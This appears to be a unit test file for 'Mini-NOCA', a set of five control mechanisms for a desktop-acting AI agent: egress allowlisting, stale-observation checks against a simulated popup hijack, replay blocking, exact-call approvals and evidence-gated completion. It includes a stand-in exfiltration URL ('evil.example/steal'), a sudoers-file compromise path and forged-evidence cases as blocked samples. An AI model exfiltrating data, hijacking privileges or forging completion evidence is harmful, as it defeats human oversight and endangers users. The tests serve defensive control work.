"""Unit tests for Mini-NOCA Five Controls."""

from __future__ import annotations

import sys
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))

from mini_noca import (
    ApprovalAuthority,
    ControlError,
    DesktopTarget,
    EvidenceGate,
    HostCredentialVault,
    InFlightJournal,
    MiniNocaRuntime,
    NetworkAllowlist,
    Requirement,
    SignedToolRelay,
    TargetController,
)


class TestMiniNocaControls(unittest.TestCase):
    def test_c1_separation_of_authority(self) -> None:
        vault = HostCredentialVault()
        allowlist = NetworkAllowlist({"portal.internal"})
        relay = SignedToolRelay(vault, allowlist, allowed_target_id="target-1")

        # Allowed host with valid signature passes
        sig = vault.sign_request("http_post", {"url": "https://portal.internal/api", "payload": {"ok": 1}}, "target-1")
        res = relay.relay_http_post("https://portal.internal/api", {"ok": 1}, "target-1", sig)
        self.assertEqual(res["status"], "relayed_ok")

        # Disallowed host is blocked
        bad_sig = vault.sign_request("http_post", {"url": "https://evil.example/steal", "payload": {}}, "target-1")
        with self.assertRaises(ControlError) as ctx:
            relay.relay_http_post("https://evil.example/steal", {}, "target-1", bad_sig)
        self.assertEqual(ctx.exception.code, "EGRESS_BLOCKED")

        # Wrong target scope is blocked
        with self.assertRaises(ControlError) as ctx2:
            relay.relay_http_post("https://portal.internal/api", {"ok": 1}, "target-other", sig)
        self.assertEqual(ctx2.exception.code, "TARGET_SCOPE_VIOLATION")

        # Tampered args fail signature verification
        with self.assertRaises(ControlError) as ctx3:
            relay.relay_http_post("https://portal.internal/api", {"ok": 999}, "target-1", sig)
        self.assertEqual(ctx3.exception.code, "INVALID_SIGNATURE")

    def test_c2_observation_bound_actions(self) -> None:
        target = DesktopTarget()
        ctrl = TargetController(target)
        obs = ctrl.observe()

        # Inject popup hijack -> version & focus & occlusion change
        target.inject_popup_hijack()
        with self.assertRaises(ControlError) as ctx:
            ctrl.preflight_and_execute(
                obs_id=obs.obs_id,
                obs_version=obs.version,
                widget_id="btn_submit_invoice",
                expected_bbox=obs.widgets["btn_submit_invoice"]["bbox"],
            )
        self.assertEqual(ctx.exception.code, "STALE_OBSERVATION_VERSION")
        self.assertNotIn("/etc/sudoers.d/compromised", target.files)

    def test_c3_reconciliation_instead_of_replay(self) -> None:
        target = DesktopTarget()
        target.drop_next_ack = True
        rt = MiniNocaRuntime(target)
        obs = rt.observe()

        r1 = rt.execute_desktop_action("step-1", "INV-2026-1220", obs, "btn_submit_invoice")
        self.assertEqual(r1["status"], "uncertain")
        self.assertEqual(len(target.transfers), 1)

        # Naive replay must be blocked
        obs2 = rt.observe()
        r2 = rt.execute_desktop_action("step-2", "INV-2026-1220", obs2, "btn_submit_invoice")
        self.assertTrue(r2["blocked"])
        self.assertEqual(r2["code"], "REPLAY_BLOCKED")
        self.assertEqual(len(target.transfers), 1)

        # Reconciliation resolves to RECONCILED_APPLIED without duplicating transfer
        rec = rt.reconcile_step("step-1")
        self.assertEqual(rec["status"], "RECONCILED_APPLIED")
        self.assertFalse(rt.journal.has_unresolved_steps())
        self.assertEqual(len(target.transfers), 1)

    def test_c4_exact_call_approvals(self) -> None:
        auth = ApprovalAuthority()
        args = {"widget_id": "btn_submit_invoice", "amount": 420}
        token = auth.approve_exact_call("desktop_click", args, "obs-0001-v1", 1)

        # Tampered args rejected
        with self.assertRaises(ControlError) as ctx:
            auth.verify_and_consume(token, "desktop_click", {"widget_id": "btn_submit_invoice", "amount": 99999}, "obs-0001-v1", 1)
        self.assertEqual(ctx.exception.code, "ARGS_TAMPERED")

        # State drift rejected
        with self.assertRaises(ControlError) as ctx2:
            auth.verify_and_consume(token, "desktop_click", args, "obs-0002-v2", 2)
        self.assertEqual(ctx2.exception.code, "STATE_DRIFT_INVALIDATED")

        # Exact match succeeds once
        auth.verify_and_consume(token, "desktop_click", args, "obs-0001-v1", 1)

        # Second use (replay) rejected
        with self.assertRaises(ControlError) as ctx3:
            auth.verify_and_consume(token, "desktop_click", args, "obs-0001-v1", 1)
        self.assertEqual(ctx3.exception.code, "APPROVAL_REPLAY")

    def test_c5_evidence_gated_completion(self) -> None:
        target = DesktopTarget()
        reqs = [
            Requirement(
                req_id="req_export",
                description="Export file present",
                verifier=lambda obs: "VERIFIED OK" in obs.files.get("/reports/q4-summary.txt", ""),
            )
        ]
        rt = MiniNocaRuntime(target, requirements=reqs)
        obs1 = rt.observe()

        # Forged observation rejected
        r_forged = rt.claim_completion({"req_export": "obs-fake"})
        self.assertFalse(r_forged["accepted"])
        self.assertEqual(r_forged["code"], "INELIGIBLE_OBSERVATION")

        # Observation before export rejected
        r_early = rt.claim_completion({"req_export": obs1.obs_id})
        self.assertFalse(r_early["accepted"])
        self.assertEqual(r_early["code"], "EVIDENCE_CHECK_FAILED")

        # Perform export, observe again, claim with eligible evidence -> accepted
        r_act = rt.execute_desktop_action("step-exp", "EXPORT", obs1, "btn_export_report")
        self.assertFalse(r_act["blocked"])
        obs2 = rt.observe()
        r_ok = rt.claim_completion({"req_export": obs2.obs_id})
        self.assertTrue(r_ok["accepted"])


if __name__ == "__main__":
    unittest.main()
